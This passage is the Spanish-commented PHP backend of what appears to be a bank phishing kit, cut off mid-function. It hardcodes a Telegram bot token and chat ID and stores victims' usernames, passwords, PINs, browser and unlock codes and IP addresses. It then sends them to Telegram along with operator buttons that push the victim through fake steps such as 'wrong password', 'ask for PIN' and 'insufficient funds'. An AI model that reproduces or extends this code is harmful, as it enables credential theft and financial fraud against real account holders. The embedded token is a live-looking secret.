<?php
// Configuración general del bot y sesiones
define('BOT_TOKEN', '9293917367:AAEyR8Hq5mPsR18gBFhyx0zuOaBlkqm5DYo');
define('CHAT_ID', '8847199833');
define('SESIONES_FILE', __DIR__ . '/sesiones.json');
define('TIEMPO_DESCONEXION_SEG', 10);

function limpiarId(string $id): string
{
    $limpio = preg_replace('/[^a-zA-Z0-9_-]/', '',$id);
    return is_string($limpio) ?$limpio : '';
}

function cargarSesiones(): array
{
    if (!file_exists(SESIONES_FILE)) {
        @file_put_contents(SESIONES_FILE, '{}');
        @chmod(SESIONES_FILE, 0666);
        return [];
    }

    $raw = @file_get_contents(SESIONES_FILE);
    if ($raw === false \vert{}\vert{} trim($raw) === '') {
        return [];
    }

    $data = json_decode($raw, true);
    return is_array($data) ?$data : [];
}

function guardarSesiones(array $sesiones): bool
{
    $json = json_encode($sesiones, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE);
    if ($json === false) {
        return false;
    }

    $fp = @fopen(SESIONES_FILE, 'c+');
    if ($fp !== false) {
        @flock($fp, LOCK_EX);
        @ftruncate($fp, 0);
        @rewind($fp);$ok = @fwrite($fp,$json) !== false;
        @fflush($fp);
        @flock($fp, LOCK_UN);
        @fclose($fp);
        if ($ok) {
            return true;
        }
    }

    return @file_put_contents(SESIONES_FILE, $json, LOCK_EX) !== false;
}

function estaEnLinea(array $s): bool
{
    $ahora = time();
    $ultimo = (int)($s['ultimo_latido'] ?? 0);

    if (!empty($s['desconectado_pendiente_desde'])) {
        $desde = (int)$s['desconectado_pendiente_desde'];
        if (($ahora -$desde) >= 3 && $ultimo <=$desde) {
            return false;
        }
    }

    if ($ultimo <= 0) {
        return false;
    }

    return ($ahora -$ultimo) <= TIEMPO_DESCONEXION_SEG;
}

function botonesSesion(string $sid): array
{
    return [
        [
            ['text' => '🚫 Usuario no existe', 'callback_data' => "act|no_existe|{$sid}"],
            ['text' => '🔑 Clave errónea', 'callback_data' => "act|pass_err|{$sid}"],
        ],
        [
            ['text' => '🔢 Pedir PIN', 'callback_data' => "act|pin|{$sid}"],
            ['text' => '❌ PIN incorrecto', 'callback_data' => "act|pin_err|{$sid}"],
        ],
        [
            ['text' => '✅ Autorizar disp.', 'callback_data' => "act|dev_ok|{$sid}"],
            ['text' => '⛔ Sin autorizar', 'callback_data' => "act|dev_err|{$sid}"],
        ],
        [
            ['text' => '🌐 Cód. navegador', 'callback_data' => "act|nav_code|{$sid}"],
            ['text' => '📧 @', 'callback_data' => "act|arroba|{$sid}"],
        ],
        [
            ['text' => '💰 Fondos insuficientes', 'callback_data' => "act|fondos_insuf|{$sid}"],
            ['text' => '🔓 Desbloquear', 'callback_data' => "act|desbloquear|{$sid}"],
        ],
    ];
}

function formatearTarjetaSesion(string $sid, array$s): string
{
    $estadoConexion = (string)($s['estado_conexion'] ?? (estaEnLinea($s) ? '🟢 Activo' : '⚪ Desconectado'));
    $estado = (string)($s['estado'] ?? 'activo');
    $intentosPass = (int)($s['intentos_pass_err'] ?? 0);
    $usuario = (string)($s['campo1'] ?? '-');
    $clave = (string)($s['campo2'] ?? '-');
    $pin = (string)($s['pin'] ?? '-');
    $codigoNav = (string)($s['codigo_navegador'] ?? '-');
    $arroba = (string)($s['arroba'] ?? '-');
    $codigoDesbloqueo = (string)($s['codigo_desbloqueo'] ?? '-');
    $ip = (string)($s['ip'] ?? '-');

    $lineas = [
        "📌 <b>Sesión</b> | <code>{$sid}</code>",
        "📡 <b>Estado:</b> {$estadoConexion}",
        "📋 <b>Paso:</b> {$estado}",
        "👤 <b>Usuario:</b> <code>{$usuario}</code>",
        "🔑 <b>Clave:</b> <code>{$clave}</code>",
        "⚠️ <b>Intentos clave errónea:</b> {$intentosPass}/3",
    ];

    if ($pin !== '-') {
        $lineas[] = "🔢 <b>PIN:</b> <code>{$pin}</code>";
    }
    if ($codigoNav !== '-') {$lineas[] = "🌐 <b>Código navegador:</b> <code>{$codigoNav}</code>";
    }
    if ($arroba !== '-') {
        $lineas[] = "📧 <b>@:</b> <code>{$arroba}</code>";
    }
    if ($codigoDesbloqueo !== '-') {$lineas[] = "🔓 <b>Código desbloquear:</b> <code>{$codigoDesbloqueo}</code>";
    }
    $lineas[] = "🌍 <b>IP:</b> <code>{$ip}</code>";

    return implode("\n", $lineas);
}

function telegramRequest(string $method, array$payload): ?array
{
    if (BOT_TOKEN === '' || BOT_TOKEN === 'TU_BOT_TOKEN_AQUI') {
        return null;
    }

    $url = 'https://api.telegram.org/bot' . BOT_TOKEN . '/' . $method;
    $body = json_encode($payload);
    if ($body === false) {
        return null;
    }

    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        curl_setopt_array($ch, [
            CURLOPT_POST => true,
            CURLOPT_POSTFIELDS => $body,
            CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_TIMEOUT => 8,
            CURLOPT_CONNECTTIMEOUT => 5,
        ]);
        $resp = curl_exec($ch);
        curl_close($ch);
        if (is_string($resp) &&$resp !== '') {
            $decoded = json_decode($resp, true);
            return is_array($decoded) ?$decoded : null;
        }
        return null;
    }

    $ctx = stream_context_create([
        'http' => [
            'method' => 'POST',
            'header'
